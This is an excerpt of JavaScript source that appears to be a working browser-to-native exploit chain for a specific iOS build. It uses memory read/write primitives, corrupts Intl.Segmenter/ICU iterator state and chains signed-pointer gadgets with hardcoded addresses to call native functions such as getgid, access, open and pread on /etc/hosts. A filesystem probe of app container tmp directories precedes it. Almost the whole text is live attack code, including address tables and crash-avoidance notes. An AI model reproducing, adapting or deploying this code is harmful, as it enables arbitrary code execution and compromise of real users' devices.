    var gSl = !!(gates._symlink && gates._symlink.ok);
    /* P1: tmp discovery (same candidate walk as sftest) */
    var tmps = [], seen = {};
    function addTmp(p) {
      p = p && String(p);
      if (p && !seen[p]) { seen[p] = 1; tmps.push(p); }
    }
    if (opts.tmp) addTmp(opts.tmp);
    try { var tsx = sys.status(); if (tsx && tsx.tmp) addTmp(tsx.tmp); } catch (e1) {}
    var parent = "/private/var/mobile/Containers/Data/PluginKitPlugin";
    var pl = sys.listdir(parent, { maxBatches: 2 });
    if (pl && pl.e) pl = sys.listdir(parent + "/", { maxBatches: 2 });
    if (pl && !pl.e) {
      for (var si = 0; si < pl.entries.length && si < 8; si++) {
        var cand = parent + "/" + pl.entries[si].name + "/tmp";
        var cst = sys.stat64(cand);
        if (!cst || cst.e) cst = sys.stat64(cand + "/");
        if (cst && !cst.e && cst.mode &&
            (parseInt(String(cst.mode).replace(/^0o/, ""), 8) & 0o170000) ===
              0o040000) addTmp(cand);
      }
    }
    var tmp = tmps.length ? tmps[0] : null;
    out.tmp = tmp;
    lg("tmp", { tmp: tmp, candidates: tmps.length });
    if (!tmp) { lg("done", { e: "notmp" }); return out; }
    var T0 = tmp.replace(/\/+$/, "");
    /* create helpers: mkdir via the guarded mutator, O_CREAT via probe */
    function mk(name, mode) {
      var p = T0 + "/" + name, r = sys.mkdir(p, mode);
      return (r && !r.e) ? { name: name, req: "0o" + (mode | 0).toString(8),
        ok: r.ok, after: modeOf(r.after), ino: r.after ? r.after.ino : null,
        before: r.before ? modeOf(r.before) : null } : r;
    }
    function cr(name) {
      var p = T0 + "/" + name, o = sys.open(p, 0x1000601, { create: 1 });
      var rec = { name: name, e: (o && o.e) || null, fd: null, mode: null,
                  ino: null, closed: 0 };
      if (o && !o.e) {
        rec.fd = o.fd;
        var st = sys.fstat64(o.fd);
        rec.mode = modeOf(st);
        rec.ino = (st && !st.e) ? st.ino : null;
        var fds = o.fds || [o.fd], k;
        for (k = 0; k < fds.length; k++) {
          var c = sys.close(fds[k]);
          if (c && c.closed === true) rec.closed++;
        }
        /* a stat by name is the second reading (mode 000 nodes answer) */
        var sn = sys.stat64(p);
        rec.statName = modeOf(sn);
      }
      return rec;
    }
    function mkp(name) {
      var p = T0 + "/" + name, r = sys.mkpath(p, 0o755);
      if (!r || r.e) return r;
      return { path: cut(p, 80), mode: r.mode, ok: r.ok, n: r.n,
               levels: (r.levels || []).map(function (x) {
                 return { path: cut(x.path, 60), ok: x.ok, mode: x.mode }; }) };
    }
    /* P2: BASELINE, no umask call yet (the inherited mask is in force) */
    var b0 = mk("oe16b0", 0o777); lg("mkdir_base", b0);
    var f0 = cr("oe16f0"); lg("creat_base", f0);
    var m0 = mkp("oe16p0/a/b"); lg("mkpath_base", m0);
    out.base = { dir: b0, file: f0, mkpath: m0 };
    /* P3: umask(0o077), then the same three creations */
    var u1 = gUm ? sys.umask(0o077) : { e: "slot:_umask" };
    lg("umask_077", u1);
    var b1 = mk("oe16b1", 0o777); lg("mkdir_077", b1);
    var f1 = cr("oe16f1"); lg("creat_077", f1);
    var m1 = mkp("oe16p1/a/b"); lg("mkpath_077", m1);
    out.u077 = { set: u1, dir: b1, file: f1, mkpath: m1 };
    /* P4: the umask(0) refusal (zero store dropped), then 0o022 */
    var u0 = gUm ? sys.umask(0) : { e: "slot:_umask" };
    lg("umask_0", u0);
    var u2 = gUm ? sys.umask(0o022) : { e: "slot:_umask" };
    lg("umask_022", u2);
    out.umaskZero = u0;
    out.umaskRestore = u2;
    /* P5: symlink(target, <tmp>/oe16l) + verification */
    var sl = gSl ? sys.symlink("/etc/hosts", T0 + "/oe16sl") : { e: "slot:_symlink" };
    lg("symlink", sl);
    out.symlink = sl;
    /* P6: a symlink whose link path is OUTSIDE the tmp must be refused by
       the guard (no call) -- the guard evidence, zero risk */
    var sg = gSl ? sys.symlink("/etc/hosts", "/private/tmp/oe16sl") : { e: "slot:_symlink" };
    lg("symlink_guard", sg);
    out.symlinkGuard = sg;
    lg("done", { tmp: tmp, umask: gUm, symlink: gSl,
                 baseDir: modeOf(b0 && b0.after ? b0.after : null) || (b0 && b0.after),
                 baseFile: f0 && f0.mode,
                 u077Dir: b1 && b1.after, u077File: f1 && f1.mode,
                 mkpathBase: !!(m0 && m0.ok),
                 mkpath077: !!(m1 && m1.ok),
                 symlinkMade: !!(sl && sl.created) });
    return out;
  }

  /* ---- RESEARCH.md §1.2.1: ANECompiler invoke-dispatcher live probe ---------
     24A437 (Guava/Air) ANECompiler std::function invoke dispatcher:
       slot   0x1ebecba28  (__AUTH_CONST+0x290b8; raw cache q 0x801000002bde7cd8)
       target 0x1abde7cd8  (__TEXT+0x89dcd8)
     One hop controls callee + x0..x3:
       x8 = [x1+0x30] >= 8, IA/0/0; callee = [[x8 & ~7]]
       x0 = [x1+0x18] (bit1 clear), x1 = [x1], x2 = [x1+8], x3 = [x1+0x10]
       blraaz callee; return discarded (epilogue reloads x0/x1 from +0x18)
     Composition: site N -> pivot -> invoke -> target (x1 = struct at h+0x700;
     zero arg qwords are JS double stores C[i] = 0, which land exact zero bits).
     Called by ?g1test=1 inside the /pl/arr row burst (before the ~500 s CPU
     cut) and exposed as window.__nc.g1testLive(logFn, opts) for the eval
     channel/Inspector.  opts.slot/opts.target override the gadget cell for a
     later Air task (same 24A437 addresses + S; slide handled here). */
  function g1testLive(log, opts) {
    opts = opts || {};
    function lg(tag, val) {
      if (typeof log !== "function") return;
      var s;
      try { s = (typeof val === "string") ? val : JSON.stringify(val); }
      catch (e) { s = null; }
      if (typeof s !== "string") s = String(val);
      if (s.length > 1500) s = s.slice(0, 1497) + "...";
      try { log(tag, s); } catch (e) {}
    }
    var out = {};
    var R = window.__rr || window.read64Any, A = window.addrof,
        X = window.NCX, PG = window.__pg;
    if (typeof R !== "function" || typeof A !== "function" || !X ||
        !PG || PG.g !== 1) {
      out.e = "nogate";
      lg("error", out);
      return out;
    }
    var M = 0x7fffffffffn, V = X.V, F = X.f, mk = X.mk, bits = X.bits;
    var S = BigInt(PG.S), Q = BigInt(PG.Tb), pf = BigInt(PG.pf), T = PG.T;
    function q(a) { try { return R(a); } catch (e) { return null; } }
    function hx(v) { return v == null ? "n" : "0x" + BigInt(v).toString(16); }
    function gate(slot, target) {
      var live = BigInt(slot) + S, tgt = BigInt(target) + S, w = q(live);
      return { slot: "0x" + BigInt(slot).toString(16), live: hx(live),
               qword: hx(w),
               masked: w == null ? null : hx(w & M),
               target: "0x" + BigInt(target).toString(16),
               want: hx(tgt),
               ok: w != null && (w & M) === tgt };
    }
    var COPY = opts.copy ? String(opts.copy) : "ane";
    var COPIES = {
      ane: [0x1ebecba28, 0x1abde7cd8],
      mps: [0x274da56e8, 0x23a643550],
      bnns: [0x2757478b8, 0x245b46228],
      mlir: [0x2d0531680, 0x28d843268]
    };
    var cp = COPIES[COPY] || COPIES.ane;
    var ivSlot = opts.slot != null ? opts.slot : cp[0];
    var ivTarget = opts.target != null ? opts.target : cp[1];
    var gIv = gate(ivSlot, ivTarget);
    var gPv = gate(0x1eb3a9308, 0x1a353425c);
    var gGid = gate(0x271421dc0, 0x237f0431c);
    var gPre = gate(0x1e84fc380, 0x237ef81d8);
    var gAcc = gate(0x1e84fc2d8, 0x237efd5c4);
    var gCls = gate(0x271421f60, 0x237ef82d8);
    var gOp = gate(0x2714220c8, 0x237efd758);
    var p0 = { S: hx(S), pf: hx(pf), copy: COPY, invoke: gIv, pivot: gPv,
               getgid: gGid, pread: gPre, close: gCls, open: gOp,
               access: gAcc };
    try { p0.ivCode = hx(q(BigInt(ivTarget) + S)); } catch (e0) {}
    out.p0 = p0;
    lg("p0", p0);
    if (!gIv.ok) {
      out.stop = "invoke-gate";
      lg("stop", { stop: "invoke-gate" });
      return out;
    }
    if (!gPv.ok) {
      out.stop = "pivot-gate";
      lg("stop", { stop: "pivot-gate" });
      return out;
    }
    var ivQ = q(BigInt(ivSlot) + S), pvQ = q(0x1eb3a9308n + S);
    var SEL = opts.sel ? String(opts.sel) : "";
    function want(k) {
      return !SEL || SEL === k || ("," + SEL + ",").indexOf("," + k + ",") >= 0;
    }

    function plant(starts, preadv) {
      var C = mk(1024), h = q(A(C) + 8n);
      if (!h) return { e: "bf" };
      C.fill(F(0x61002000210061n));
      var XS = "";
      for (var i = 0; i < 200; i++) XS += "a! ";
      var g = new Intl.Segmenter("en", { granularity: "sentence" }).segment(XS);
      var t = g[Symbol.iterator]();
      var u = (q(A(t) + 0x10n) || 0n) + 0x88n;
      if ((q(u) & 0xffffffffn) !== 0x345ad82cn) return { e: "magic" };
      /* g1s: advance the REAL iterator once before faking the table, so the
         RBBI native index is > chunkNativeStart when the walk next syncs */
      if (preadv) { try { t.next(); } catch (eA) {} }
      var nl = q(pf + 0x18n) || 0n, r = 1, tq, k;
      for (k = 0; k < 14; k++) {
        tq = q(pf + 8n * BigInt(k));
        if (!tq) tq = nl;
        if (!V(Q + 8n * BigInt(k), tq)) r = 0;
      }
      if (r !== 1) return { e: "tfill", k: k };
      r = V(u + 0x18n, 0x1000000000000n) &&
          V(u + 0x28n, 0x8000000100000000n) && V(u + 0x30n, h) &&
          V(u + 0x38n, Q) && V(u + 0x70n, 1n) &&
          /* [ut+0x20] LAST: the [ut+0x28] store stands on it and bumps its
             high32 to 1 (RESEARCH.md), so an earlier write is not exact.
             A zero value is silently dropped by write64Any: start=0 stages
             now fail closed here instead of crashing in setNativeIndex. */
          V(u + 0x20n, starts == null ? 1n : BigInt(starts));
      if (!r) return { e: "plant" };
      return { C: C, h: h, t: t, u: u };
    }

    /* callee arg order is x0,x1,x2,x3 -> struct offsets +0x18,+0,+8,+0x10.
       bit1=1: x0 becomes struct+0x18 (pointer) and the clean retab epilogue
       returns with x0 = callee return; bit1=0: controlled x0, but after the
       call the gadget tail-calls _free([x0_arg]) -- safe only when x0_arg==0.
       direct=true: site N calls the invoke slot directly (x1 = u+0x10); else
       site N -> pivot -> invoke. */
    function fire(p, calleeQ, args, bit1, direct, dry, early, n) {
      var C = p.C, h = p.h, j, a, off, ci, zd = [],
          offs = [0x18, 0, 8, 0x10];
      if (!V(h + 0x6f0n, calleeQ)) return { e: "callee" };
      for (j = 0; j < 4; j++) {
        a = args[j]; off = offs[j]; ci = 224 + (off >> 3);
        if (a === 0n || a === 0) {
          C[ci] = 0;
          if (typeof C[ci] !== "number" || bits(C[ci]) !== 0n)
            return { e: "zero", j: j };
          zd.push(j + ":" + hx(bits(C[ci])));
        } else {
          if (!V(h + 0x700n + BigInt(off), BigInt(a)))
            return { e: "arg", j: j };
        }
      }
      var x8v = early ? 0n : (h + 0x6f0n + (bit1 ? 2n : 0n));
      if (early) {
        C[230] = 0;
        if (typeof C[230] !== "number" || bits(C[230]) !== 0n)
          return { e: "earlyzero" };
      } else if (!V(h + 0x730n, x8v)) return { e: "x8" };
      if (opts.diag) lg("trig", { direct: !!direct, bit1: !!bit1,
        dry: !!dry, early: !!early, x8: hx(x8v),
        x8m: hx(q(h + 0x730n)), x0: hx(q(h + 0x718n)),
        x1: hx(q(h + 0x700n)), x2: hx(q(h + 0x708n)),
        x3: hx(q(h + 0x710n)), cal: hx(calleeQ),
        calm: hx(q(h + 0x6f0n)), u10: hx(q(p.u + 0x10n)),
        q20: hx(q(Q + 0x20n)), zero: zd });
      if (dry) return { xe: "", zero: zd, dry: true };
      if (direct) {
        T[4] = F(ivQ);
        if (q(Q + 0x20n) !== ivQ) return { e: "tab" };
        if (!V(p.u + 0x10n, h + 0x700n)) return { e: "x1" };
      } else {
        T[4] = F(pvQ);
        if (q(Q + 0x20n) !== pvQ) return { e: "tab" };
        if (!V(p.u + 0x10n, h + 0x700n)) return { e: "x1" };
        if (!V(p.u + 0x00n, ivQ)) return { e: "iv" };
        if (!V(p.u + 0x08n, h + 0x800n)) return { e: "x0" };
      }
      if (opts.diag) lg("go", { t4: hx(q(Q + 0x20n)),
        u10: hx(q(p.u + 0x10n)), u: hx(p.u), h: hx(p.h),
        x8m: hx(q(p.h + 0x730n)), calm: hx(q(p.h + 0x6f0n)) });
      var xe = "", res = [], val, done, rr;
      for (var k = 0; k < (n || 1); k++) {
        if (n) lg("loop_pre", { k: k, u28: hx(q(p.u + 0x28n)),
          u10: hx(q(p.u + 0x10n)), u20: hx(q(p.u + 0x20n)), t4: hx(q(Q + 0x20n)) });
        xe = "";
        val = null; done = null;
        try { rr = p.t.next(); val = rr && rr.value; done = rr && rr.done; }
        catch (x) { xe = String(x && x.message || x).slice(0, 80); }
        if (n) lg("loop_post", { k: k, xe: xe, done: done,
          val: typeof val === "string" ? val.slice(0, 32) : String(val),
          u20: hx(q(p.u + 0x20n)), u28: hx(q(p.u + 0x28n)) });
        res.push(xe);
        if (xe) break;
      }
      return { xe: xe, loop: n ? res : undefined, zero: zd };
    }

    function firePlain(p, calleeQ) {
      T[4] = F(pvQ);
      if (q(Q + 0x20n) !== pvQ) return { e: "tab" };
      if (!V(p.u + 0x10n, 1n) || !V(p.u + 0x00n, calleeQ) ||
          !V(p.u + 0x08n, 1n)) return { e: "plant" };
      var xe = "";
      try { p.t.next(); } catch (x) {
        xe = String(x && x.message || x).slice(0, 80);
      }
      return { xe: xe };
    }

    /* bit1=1 open shape: x0 = struct+0x18 points at the inline path (<=24 B),
       x1 = [struct+0] flags, x2 = [struct+8] mode, x3 = [struct+0x10]. */
    function fireOpen(p, calleeQ, path, n) {
      var C = p.C, h = p.h, b = [], i;
      for (i = 0; i < path.length; i++) b.push(path.charCodeAt(i));
      if (b.length > 23) return { e: "path" };
      if (!V(h + 0x6f0n, calleeQ)) return { e: "callee" };
      C[224] = 0; C[225] = 0; C[226] = 0; C[229] = 0;
      for (i = 0; i < 24; i += 8) {
        var w = 0n;
        for (var j = 0; j < 8; j++)
          w |= BigInt(i + j < b.length ? b[i + j] : 0) << BigInt(8 * j);
        if (w !== 0n) {
          if (!V(h + 0x718n + BigInt(i), w)) return { e: "pathw", i: i };
        } else {
          C[227 + (i >> 3)] = 0;
        }
      }
      if (!V(h + 0x730n, h + 0x6f2n)) return { e: "x8" };
      if (opts.diag) lg("trig", { open: true, x0: hx(h + 0x718n),
        x1: hx(q(h + 0x700n)), x2: hx(q(h + 0x708n)),
        x3: hx(q(h + 0x710n)), cal: hx(calleeQ), want: path,
        p0: hx(q(h + 0x718n)), p1: hx(q(h + 0x720n)) });
      T[4] = F(ivQ);
      if (q(Q + 0x20n) !== ivQ) return { e: "tab" };
      if (!V(p.u + 0x10n, h + 0x700n)) return { e: "x1" };
      var xe = "", res = [], val, done, rr;
      for (var k = 0; k < (n || 1); k++) {
        if (n) lg("loop_pre", { k: k, u28: hx(q(p.u + 0x28n)),
          u10: hx(q(p.u + 0x10n)), u20: hx(q(p.u + 0x20n)),
          u0: hx(q(p.u)), u8: hx(q(p.u + 8n)), t4: hx(q(Q + 0x20n)) });
        xe = ""; val = null; done = null;
        try { rr = p.t.next(); val = rr && rr.value; done = rr && rr.done; }
        catch (x) { xe = String(x && x.message || x).slice(0, 80); }
        if (n) lg("loop_post", { k: k, xe: xe, done: done,
          val: typeof val === "string" ? val.slice(0, 32) : String(val),
          u20: hx(q(p.u + 0x20n)), u28: hx(q(p.u + 0x28n)) });
        res.push(xe);
        if (xe) break;
      }
      return { xe: xe, loop: n ? res : undefined };
    }

    function stage(tag, bit1, direct, calleeSlot, calleeQ, args) {
      if (!calleeQ) return { e: "gate" };
      var p = plant();
      if (p.e) { lg(tag, p); return p; }
      lg(tag + "_plant", { h: hx(p.h), u: hx(p.u) });
      var r = fire(p, calleeQ, args, bit1, direct);
      lg(tag, r);
      return r;
    }

    var gidQ = gGid.ok ? q(0x271421dc0n + S) : null;

    /* P0 direct pivot -> _getgid (the established shape; harness sanity) */
    if (gidQ && want("dir")) {
      var pp = plant();
      if (pp.e) { out.dir = pp; lg("dir", pp); }
      else {
        var rp = firePlain(pp, gidQ);
        out.dir = rp;
        lg("dir", rp);
      }
    }
    /* P0b same struct bytes in the chunk, but call _getgid via pivot
       directly (isolates chunk-text mutation from the invoke gadget) */
    if (gidQ && want("dir2")) {
      var pd = plant();
      if (!pd.e) {
        var wd = fire(pd, gidQ, [0n, 0n, 0n, 0n], true, true, true);
        var rd = wd.e ? wd : firePlain(pd, gidQ);
        out.dir2 = rd;
        lg("dir2", rd);
      }
    }
    /* P0c invoke gadget entry/exit with x8=0 -> b.lo straight to retab */
    if (gidQ && (want("invlo") || want("invlo_p"))) {
      var pe = plant();
      if (pe.e) { out.invlo = pe; lg("invlo", pe); }
      else {
        lg("invlo_plant", { h: hx(pe.h), u: hx(pe.u) });
        var re = fire(pe, gidQ, [0n, 0n, 0n, 0n], false,
                      want("invlo"), false, true);
        out.invlo = re;
        lg("invlo", re);
      }
    }
    /* P1 direct site N -> invoke -> _getgid, bit1=1 (clean retab, x0=501) */
    if (gidQ && want("inv1")) out.inv1 = stage("inv1", true, true,
                               0x271421dc0n, gidQ, [0n, 0n, 0n, 0n]);
    /* P2 direct site N -> invoke -> _getgid, bit1=0 (tail _free(0)) */
    if (gidQ && want("inv0")) out.inv0 = stage("inv0", false, true,
                               0x271421dc0n, gidQ, [0n, 0n, 0n, 0n]);

    /* ---- g1s: chunkNativeStart=0 -----------------------------------------
       The crash .ips of the previous invlo_p roll shows the FIRST [pf+0x20]
       call of the walk comes from utext_setNativeIndex with x1 = the RBBI
       native index (0), so the invoke gadget faulted at ldr x8,[x1,#0x30]
       (KERN_INVALID_ADDRESS 0x30) before any dispatch.  With chunkNativeStart
       ([ut+0x20]) = 0 that call is skipped (i >= start and i < limit); the
       next [pf+0x20] call is _utext_next32's, which passes x1 = [ut+0x10] =
       our struct.  Each stage re-plants a fresh iterator. */
    if (gidQ && want("dirs")) {
      var pds = plant(0);
      if (pds.e) { out.dirs = pds; lg("dirs", pds); }
      else { var rds = firePlain(pds, gidQ); out.dirs = rds; lg("dirs", rds); }
    }
    /* ---- ptab: what the provider table really holds ----------------------
       Passive: read [ut+0x38] and its 14 entries (masked; S=0 on Guava so the
       masked value IS the static cache address).  Offline each entry can be
       disassembled to name the function site N / the f18 tail call use. */
    if (want("ptab")) {
      var ptb = plant(0);
      if (ptb.e) { out.ptab = ptb; lg("ptab", ptb); }
      else {
        var ptq = q(ptb.u + 0x38n) || 0n, pte = [];
        for (var kt = 0; kt < 14; kt++) pte.push(hx((q(ptq + 8n * BigInt(kt)) || 0n) & M));
        var ptb2 = { pf: hx(ptq), u18: hx(q(ptb.u + 0x18n)),
                     u20: hx(q(ptb.u + 0x20n)), u28: hx(q(ptb.u + 0x28n)),
                     u70: hx(q(ptb.u + 0x70n)), e: pte };
        out.ptab = ptb2; lg("ptab", ptb2);
      }
    }
    /* ---- p20: does one next() change [ut+0x20]? -------------------------
       Safe shape: site N -> pivot -> _getgid, one next(), start=1 (the value
       the walk can actually hold; a zero start is dropped by write64Any).  If
       the pre-call native-index helper ([pf+0x18]) or anything else rewrites
       chunkNativeStart ([ut+0x20]) to > the RBBI index, the next
       setNativeIndex(i) takes its i < start arm and re-enters the invoke
       gadget with x1=0 -- the .ips root cause. */
    if (gidQ && want("p20")) {
      var p20v = plant(1);
      if (p20v.e) { out.p20 = p20v; lg("p20", p20v); }
      else {
        var p20pre = { u20: hx(q(p20v.u + 0x20n)), u10: hx(q(p20v.u + 0x10n)),
                       u18: hx(q(p20v.u + 0x18n)), u28: hx(q(p20v.u + 0x28n)) };
        V(p20v.u + 0x10n, 1n); V(p20v.u + 0x00n, gidQ); V(p20v.u + 0x08n, 1n);
        T[4] = F(pvQ);
        var p20xe = "";
        try { p20v.t.next(); } catch (x) { p20xe = String(x && x.message || x).slice(0, 80); }
        var p20r = { pre: p20pre, xe: p20xe,
                     u20: hx(q(p20v.u + 0x20n)), u10: hx(q(p20v.u + 0x10n)),
                     u18: hx(q(p20v.u + 0x18n)), u28: hx(q(p20v.u + 0x28n)) };
        out.p20 = p20r; lg("p20", p20r);
      }
    }
    if (gidQ && want("inv1s")) {
      var ps = plant(0);
      if (ps.e) { out.inv1s = ps; lg("inv1s", ps); }
      else {
        lg("inv1s_plant", { h: hx(ps.h), u: hx(ps.u) });
        var rs = fire(ps, gidQ, [0n, 0n, 0n, 0n], true, true, false, false, 3);
        out.inv1s = rs; lg("inv1s", rs);
      }
    }
    /* proof shape: invoke -> _access("/etc/hosts", F_OK).  A 0 return makes
       _utext_next32 return -1, so t.next() ends (done:true) -- an observable
       sign that the blraaz dispatch really ran, with no side effects.
       ONE next() only: after the first access the UText's chunk fields are
       updated by ICU, and a second next() re-enters setNativeIndex with the
       updated chunkNativeStart -- the confirmed x1=0 crash path.
       NOTE: with the reordered plant a start=0 stage fails closed at the
       [ut+0x20] zero store (write64Any drops it); use accv (start=1). */
    var accQ = gAcc.ok ? q(0x1e84fc2d8n + S) : null;
    if (accQ && want("accs")) {
      var pa = plant(0);
      if (pa.e) { out.accs = pa; lg("accs", pa); }
      else {
        /* fail closed unless chunkNativeStart is EXACTLY 0: a stale bump
           (0x100000001) makes setNativeIndex re-enter the gadget with x1=0,
           the confirmed crash path, before _utext_next32 ever runs. */
        var pa20 = q(pa.u + 0x20n);
        if (pa20 !== 0n) { out.accs = { e: "start", v: hx(pa20) };
                           lg("accs", out.accs); }
        else {
          lg("accs_plant", { h: hx(pa.h), u: hx(pa.u), u20: hx(pa20) });
          var ra = fireOpen(pa, accQ, "/etc/hosts", 1);
          out.accs = ra; lg("accs", ra);
        }
      }
    }
    /* accp: start=1 (the only exact value) and force a break-cache MISS by
       poking the RBBI's native position ([RBBI+0x13c] = [ut+0xb4]) to 2.
       setNativeIndex(2) then skips its [pf+0x20] call (2 >= start, 2 < limit),
       leaves chunkOffset=1, and the following _utext_next32 must call
       [pf+0x20] with x1=[ut+0x10] = our struct.  Unlike accv (pre-advance),
       the cache is cold, so the UText really is read. */
    if (accQ && want("accp")) {
      var pp = plant(1);
      if (pp.e) { out.accp = pp; lg("accp", pp); }
      else {
        var bi = pp.u - 0x88n, pq = q(bi + 0x13cn) || 0n;
        var pnew = (pq & 0xffffffff00000000n) | 2n;
        var pok = V(bi + 0x13cn, pnew);
        lg("accp_pos", { u: hx(pp.u), was: hx(pq), now: hx(q(bi + 0x13cn)),
                         ok: pok });
        if (pok) {
          var rp = fireOpen(pp, accQ, "/etc/hosts", 1);
          out.accp = rp; lg("accp", rp);
        }
      }
    }
    /* accv: variant B (RESEARCH.md §1.2.1) -- advance the REAL
       iterator once BEFORE faking the table; the RBBI native index is then
       >= chunkNativeStart (1), so setNativeIndex skips its [pf+0x20] call by
       the i < start test, and _utext_next32 is the first access caller. */
    if (accQ && want("accv")) {
      var pvac = plant(1, true);
      if (pvac.e) { out.accv = pvac; lg("accv", pvac); }
      else {
        lg("accv_plant", { h: hx(pvac.h), u: hx(pvac.u) });
        var rac = fireOpen(pvac, accQ, "/etc/hosts", 1);
        out.accv = rac; lg("accv", rac);
      }
    }
    /* keep chunkNativeStart=1 but advance the real iterator once first: the
       RBBI index is then >= 1, so setNativeIndex skips its [pf+0x20] call by
       the i < chunkNativeStart test instead of by start=0. */
    if (gidQ && want("inv1v")) {
      var pv2 = plant(1, true);
      if (pv2.e) { out.inv1v = pv2; lg("inv1v", pv2); }
      else {
        lg("inv1v_plant", { h: hx(pv2.h), u: hx(pv2.u) });
        var rv2 = fire(pv2, gidQ, [0n, 0n, 0n, 0n], true, true, false, false, 3);
        out.inv1v = rv2; lg("inv1v", rv2);
      }
    }

    /* ---- RESEARCH.md §1.3.3: retcap gate + ONE retcap -> _getgid call --
       retcap is the libcorecrypto return-capture gadget 0x1d2b7ed30
       (pacibsp; ...; ldr x8,[x0,#0x10]; blraaz x8; str x0,[x19,#0x20];
       ... retab).  On 24A437 its __AUTH_CONST slot is 0x1ef1affa8; the
       24A446 census slot 0x1ef1b0348 masks to 0x1d2c50000 on this build (a
       different function, slot drift -0x3a0; RESEARCH.md §1.3.2).
       Gate (read-only): read the slot live, require
       (q & 0x7fffffffff) == 0x1d2b7ed30 + S, then the 11-instruction body.
       Chain: site N -> pivot -> retcap -> _getgid.
         pivot:  x3=[ut+0], x0=[ut+8]=P; braaz x3 (x30 stays the site N return)
         retcap: x19=P; x8=[P+0x10]=live _getgid qword; blraaz x8
         _getgid(P, 1, 1, ...) -> x0 = 0x1f5; str x0,[P+0x20]
       Variant B: pre-advance the real iterator once (RBBI index >= 1), so
       utext_setNativeIndex skips its [pf+0x20] call and _utext_next32 is the
       first caller.  ONE next(), no retry, no loop; a surviving sentinel is
       reported, never retried. */
    var RC_PFX = [0xa9be4ff4d503237fn, 0x910043fda9017bfdn,
                  0xf9400808aa0003f3n, 0xf9001260d63f091fn,
                  0xa8c24ff4a9417bfdn];
    function rcCode(addr) {
      var w = [], i, ok = true;
      for (i = 0; i < 6; i++) w.push(q(addr + 8n * BigInt(i)));
      for (i = 0; i < RC_PFX.length; i++) if (w[i] !== RC_PFX[i]) ok = false;
      if (w[5] == null || (w[5] & 0xffffffffn) !== 0xd65f0fffn) ok = false;
      return { ok: ok, q: w.map(hx) };
    }
    var rcSlot = 0x1ef1affa8n + S, rcTgt = 0x1d2b7ed30n + S;
    var rcMapLo = 0x1d0400000n + S, rcMapHi = 0x1d7c8c000n + S;
    var rcW = q(rcSlot), rcM = rcW == null ? null : (rcW & M);
    var rcInMap = rcM != null && rcM >= rcMapLo && rcM < rcMapHi;
    var rcC = rcInMap ? rcCode(rcM) : { ok: false, q: [] };
    var gRc = { slot: hx(rcSlot), qword: hx(rcW), masked: hx(rcM),
                target: hx(rcTgt), want: hx(rcTgt), inMap: rcInMap,
                code: rcC.ok, codeQ: rcC.q,
                ok: rcW != null && rcM === rcTgt && rcC.ok };
    var rcQ = gRc.ok ? rcW : null;
    if (want("retcap") || want("capgid")) { out.retcap = gRc; lg("retcap", gRc); }
    if (want("capgid")) {
      if (!gRc.ok) {
        out.capgid = { e: "gate:retcap" };
        lg("capgid", out.capgid);
      } else if (!gidQ || !gPv.ok) {
        out.capgid = { e: "gate:callee" };
        lg("capgid", out.capgid);
      } else {
        var pcr = plant(1, true);
        if (pcr.e) { out.capgid = pcr; lg("capgid", pcr); }
        else {
          var Pcr = pcr.h + 0x700n, Ccr = pcr.C, okW = 1;
          /* descending: P+0x20 first, then P+0x10; ut+0x10, ut+8, ut+0. */
          okW = V(Pcr + 0x20n, 0xdeadbeefdeadbeefn) && okW;
          okW = V(Pcr + 0x10n, gidQ) && okW;
          okW = V(pcr.u + 0x10n, 1n) && okW;
          okW = V(pcr.u + 0x08n, Pcr) && okW;
          okW = V(pcr.u + 0x00n, rcQ) && okW;
          T[4] = F(pvQ);
          var tabOk = q(Q + 0x20n) === pvQ;
          var cgPre = { h: hx(pcr.h), u: hx(pcr.u), P: hx(Pcr),
                        C226: hx(bits(Ccr[226])), C228: hx(bits(Ccr[228])),
                        u0: hx(q(pcr.u)), u8: hx(q(pcr.u + 8n)),
                        u10: hx(q(pcr.u + 0x10n)), u20: hx(q(pcr.u + 0x20n)),
                        t4: hx(q(Q + 0x20n)), cell: hx(gidQ),
                        calleeAtP10: bits(Ccr[226]) === gidQ,
                        writesOk: !!okW, tab: tabOk };
          lg("capgid_trig", cgPre);
          if (!okW || !tabOk || bits(Ccr[226]) !== gidQ) {
            out.capgid = { e: "prep", pre: cgPre };
            lg("capgid", out.capgid);
          } else {
            var cgXe = "";
            try { pcr.t.next(); } catch (x) {
              cgXe = String(x && x.message || x).slice(0, 80);
            }
            var cgRet = bits(Ccr[228]);
            out.capgid = { xe: cgXe, ret: hx(cgRet), want: "0x1f5",
                           ok: cgRet === 0x1f5n,
                           sentinelIntact: cgRet === 0xdeadbeefdeadbeefn };
            lg("capgid", out.capgid);
          }
        }
      }
    }

    /* P3 close fd 0 (bit1=0, x0=0 -> tail _free(0)), then bit1=1 open
       "/etc/hosts" with flags=0/mode=0 -> fd 0; pread(fd=0, buf, 4, off)
       proves x0..x3 land (offset 4 = " Hos", offset 0 = "##\n#" on the
       213-byte standard hosts file). */
    var closeQ = gCls.ok ? q(0x271421f60n + S) : null;
    var openQ = gOp.ok ? q(0x2714220c8n + S) : null;
    var preQ = gPre.ok ? q(0x1e84fc380n + S) : null;
    if (closeQ && want("close0")) out.cls = stage("close0", false, true,
                                0x271421f60n, closeQ, [0n, 0n, 0n, 0n]);
    if (openQ && want("open")) {
      var po = plant();
      if (po.e) { out.op = po; lg("open", po); }
      else {
        lg("open_plant", { h: hx(po.h), u: hx(po.u) });
        var ro = fireOpen(po, openQ, "/etc/hosts");
        out.op = ro;
        lg("open", ro);
      }
    }
    function preadCall(offset, tag) {
      if (!preQ) { var z = { e: "gate" }; lg(tag, z); return z; }
      var p = plant();
      if (p.e) { lg(tag, p); return p; }
      var h = p.h, C = p.C, i;
      for (i = 0; i < 8; i++)
        V(h + 0x480n + 8n * BigInt(i), 0x5a5a5a5a5a5a5a5an);
      var r = fire(p, preQ, [0n, h + 0x480n, 4n, BigInt(offset)], false, true);
      if (r.e) { lg(tag, r); return r; }
      var qv = (typeof C[144] === "number") ? bits(C[144]) : null;
      if (qv == null) { var ze = { e: "buf" }; lg(tag, ze); return ze; }
      var hex = "", txt = "";
      for (var j = 0; j < 4; j++) {
        var b = Number((qv >> BigInt(8 * j)) & 0xffn);
        hex += ("0" + b.toString(16)).slice(-2);
        txt += (b >= 32 && b < 127) ? String.fromCharCode(b) : ".";
      }
      var want = (offset === 4) ? "20486f73" : "23230a23";
      var res = { off: offset, ok: hex === want, hex: hex, text: txt,
                  want: want, q: hx(qv), xe: r.xe };
      lg(tag, res);
      return res;
    }
    if (want("pre4")) out.pre4 = preadCall(4, "pre4");
    if (want("pre0")) out.pre0 = preadCall(0, "pre0");

